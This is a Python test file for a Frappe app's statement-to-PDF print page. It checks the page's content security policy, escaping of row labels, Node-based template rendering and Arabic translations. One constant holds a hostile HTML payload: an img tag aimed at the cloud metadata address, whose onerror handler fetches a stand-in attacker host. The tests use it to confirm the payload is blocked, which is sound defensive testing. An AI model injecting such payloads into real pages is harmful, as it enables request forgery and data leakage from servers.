# Copyright (c) 2026, Shams Dubai Contracting Est. (SDCE) and contributors
# For license information, please see LICENSE
"""The page that card.statement_print gives to the Chrome PDF generator when a JS print format other than the
standard one is chosen (FR-216): its content security policy, the runtime that renders the template (run here
with Node, without Chrome), and the Arabic texts of the module. Fake rows only."""

import html
import json
import re
import shutil
import subprocess
from unittest import skipUnless
from urllib.parse import urlsplit

import frappe
from frappe.tests import IntegrationTestCase

from card import statement_print
from card.tests.test_controllers import _ensure_masters

HOSTILE = '<img src="http://169.254.169.254/latest/meta-data" onerror="fetch(\'http://evil.example/x\')">'

# Runs the three scripts of a page the way the page does (the runtime, Frappe's microtemplate.js, the render call)
# in a bare context with a stub document, and prints what the template wrote into the page body.
HARNESS = r"""
const fs = require("fs");
const vm = require("vm");
const html = fs.readFileSync(0, "utf8");
const data = /<script type="application\/json" id="card-statement-data">([\s\S]*?)<\/script>/.exec(html)[1];
const scripts = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((m) =>
	m[1].replace(/<\\\/script/g, "</script"),
);
const target = { innerHTML: "" };
const sandbox = {
	document: { getElementById: (id) => (id === "card-statement-data" ? { textContent: data } : target) },
};
sandbox.window = sandbox;
vm.createContext(sandbox);
for (const script of scripts) vm.runInContext(script, sandbox);
process.stdout.write(target.innerHTML);
"""


class TestStatementPrintPage(IntegrationTestCase):
	@classmethod
	def setUpClass(cls):
		super().setUpClass()
		cls._m = _ensure_masters()

	def tearDown(self):
		frappe.set_user("Administrator")
		frappe.db.rollback()

	def _page(self, template, rows=None, orientation=None):
		fmt = frappe._dict(name="Fake statement format", html=template, css="")
		columns = [{"fieldname": "label", "label": "Description", "fieldtype": "Data"}]
		return statement_print.template_page(
			"Equipment Supplier Statement",
			fmt,
			{"company": self._m["company"]},
			columns,
			rows if rows is not None else [{"label": "Row one"}],
			[],
			{},
			orientation,
		)

	def _render(self, page):
		done = subprocess.run(
			["node", "-e", HARNESS], input=page, capture_output=True, text=True, encoding="utf-8", timeout=60
		)
		self.assertEqual(done.returncode, 0, done.stderr)
		return done.stdout

	def _payload(self, page):
		return json.loads(page.split('id="card-statement-data">', 1)[1].split("</script>", 1)[0])

	# ---------- security review S1: the server's Chrome loads and sends nothing ----------

	def test_page_carries_a_policy_that_stops_outbound_requests(self):
		page = self._page("<div>{%= __('Net') %}</div>", [{"label": HOSTILE}])
		meta = re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)">', page)
		self.assertIsNotNone(meta)
		policy = html.unescape(meta.group(1))
		for directive in (
			"default-src 'none'",
			"connect-src 'none'",
			"form-action 'none'",
			"base-uri 'none'",
			"script-src 'unsafe-inline' 'unsafe-eval'",
		):
			self.assertIn(directive, policy)
		# images, fonts and styles come from the site's own origin only (and data: for images and fonts)
		origin = "{0.scheme}://{0.netloc}".format(urlsplit(frappe.utils.get_url()))
		self.assertIn(f"img-src {origin} data:", policy)
		self.assertIn(f"font-src {origin} data:", policy)
		self.assertNotIn("*", policy)
		self.assertNotIn("169.254", policy)
		self.assertNotIn("evil.example", policy)
		# the policy is in force before any style or script of the page
		self.assertLess(page.index("Content-Security-Policy"), page.index("<link"))
		self.assertLess(page.index("Content-Security-Policy"), page.index("<script"))

	def test_hostile_row_label_is_data_not_markup_in_the_page(self):
		page = self._page("<div>{%= row_label %}</div>", [{"label": HOSTILE}])
		# the rows travel as JSON inside a script: no tag of the label is in the page markup
		self.assertNotIn("<img", page)
		self.assertEqual(self._payload(page)["rows"][0]["label"], HOSTILE)

	@skipUnless(shutil.which("node"), "Node is not installed")
	def test_a_template_that_escapes_prints_a_hostile_label_as_text(self):
		page = self._page(
			"{% for (var i = 0; i < data.length; i++) { %}<p>{%= frappe.utils.escape_html(data[i].label) %}</p>{% } %}",
			[{"label": HOSTILE}],
		)
		out = self._render(page)
		self.assertNotIn("<img", out)
		self.assertIn("&lt;img src=&quot;http://169.254.169.254/latest/meta-data&quot;", out)

	# ---------- code review F5: the runtime renders a real template (Node, no Chrome) ----------

	@skipUnless(shutil.which("node"), "Node is not installed")
	def test_runtime_renders_the_template_with_rows_translations_and_currency(self):
		company = self._m["company"]
		code = frappe.get_cached_value("Company", company, "default_currency")
		info = frappe.db.get_value("Currency", code, ["symbol", "symbol_on_right"], as_dict=True)
		symbol = info.symbol or code
		page = self._page(
			"<h1>{%= title %}</h1>"
			"{% for (var i = 0; i < data.length; i++) { %}"
			"<p class='row'>{%= frappe.utils.escape_html(data[i].label) %}</p>{% } %}"
			"<p id='net'>{%= format_currency(1234.5) %}</p>"
			"<p id='other'>{%= format_currency(1234.5, 'ZZZ', 0) %}</p>"
			"<p id='tr'>{%= __('Net') %}</p>",
			[{"label": "Row one"}, {"label": "Row two"}],
		)
		payload = self._payload(page)
		self.assertEqual(payload["currency"], code)
		out = self._render(page)
		self.assertEqual(out.count("<p class='row'>"), 2)
		self.assertIn("Row one", out)
		self.assertIn("Row two", out)
		self.assertIn(frappe._("Equipment Supplier Statement"), out)
		net = re.search(r"<p id='net'>(.*?)</p>", out).group(1)
		# the amount is formatted with two decimals and carries the symbol of the company currency, on its side
		self.assertEqual(re.sub(r"\D", "", net), "123450")
		if frappe.db.get_default("hide_currency_symbol") in ("1", "Yes"):
			self.assertEqual(net.strip(), re.sub(r"[^\d.,]", "", net))
		elif info.symbol_on_right:
			self.assertTrue(net.strip().endswith(symbol), net)
		else:
			self.assertTrue(net.strip().startswith(symbol), net)
		if frappe.db.get_default("hide_currency_symbol") not in ("1", "Yes"):
			self.assertIn(symbol, net)
		# another currency is passed through: its own code, as the site has no symbol for it, no decimals asked
		other = re.search(r"<p id='other'>(.*?)</p>", out).group(1)
		self.assertEqual(re.sub(r"\D", "", other), "1235")
		self.assertIn("ZZZ", other)

	@skipUnless(shutil.which("node"), "Node is not installed")
	def test_runtime_reports_a_broken_template_in_the_page(self):
		out = self._render(self._page("{%= no_such_function() %}"))
		self.assertIn('id="card-statement-error"', out)

	# ---------- code review F2: the messages of the module are translated ----------

	def test_the_messages_of_the_module_are_translated_to_arabic(self):
		with open(frappe.get_app_path("card", "locale", "ar.po"), encoding="utf-8") as f:
			po = f.read()
		with open(frappe.get_app_path("card", "locale", "main.pot"), encoding="utf-8") as f:
			pot = f.read()
		for msgid in (
			"Invalid print settings",
			"Print Format {0} is not an enabled print format of the report {1}.",
			"Print Format {0} cannot be used for the PDF of this statement: it is not a JS format.",
			"Letter Head {0} was not found or is disabled.",
			"This Frappe version cannot add a letter head to the PDF of a report.",
			"The print format could not be rendered.",
			"The name {0} is already used by another equipment of this company. Use another number.",
		):
			self.assertRegex(po, rf'msgid "{re.escape(msgid)}"\nmsgstr "[^"]+"', msgid)
			self.assertIn(f'msgid "{msgid}"\nmsgstr ""\n', pot, msgid)
		# the numbered-name messages (FR-214) are in the template too, and the help texts are gone (F3)
		for msgid in (
			"Numbered name prefix",
			"Equipment {0} is numbered: its name stays {1} with a number.",
			"Numbered name",
			"The name {0} is already used by equipment {1}. Use another number.",
			"Number already used",
			"Asset name changed from {0} to {1} by equipment {2}.",
			"Equipment of type {0} is numbered: the name is set to {1}.",
			"Asset name not changed",
		):
			self.assertIn(f'msgid "{msgid}"\nmsgstr ""\n', pot, msgid)
		for gone in ("Leave empty: the next number is given on save", "Equipment of this type is named with"):
			self.assertNotIn(gone, po)
			self.assertNotIn(gone, pot)
